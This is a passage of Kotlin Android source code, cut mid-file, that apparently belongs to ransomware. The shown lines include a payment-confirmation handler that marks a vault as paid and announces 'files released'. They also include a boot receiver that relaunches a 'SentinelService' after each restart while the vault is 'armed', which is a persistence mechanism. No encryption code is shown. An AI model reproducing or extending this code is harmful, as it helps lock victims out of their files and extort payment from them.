                    runOnUiThread { info.text = "Init failed: ${e.message}" }
                }
        }.start()
    }

    private fun succeed() {
        if (Vault.paid(this)) return
        Vault.pay(this, true)
        Escort.childOpen = false
        handler.removeCallbacks(poller)
        Toast.makeText(this, "Payment confirmed — files released", Toast.LENGTH_LONG).show()
        finish()
    }

    override fun onDestroy() {
        handler.removeCallbacks(poller)
        Escort.childOpen = false
        runCatching { web.destroy() }
        super.onDestroy()
    }
}

// ============================================================ BOOT

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val a = intent.action ?: return
        if (a != Intent.ACTION_BOOT_COMPLETED && a != Intent.ACTION_LOCKED_BOOT_COMPLETED) return
        if (!Vault.armed(context)) return
        SentinelService.start(context)
    }
}
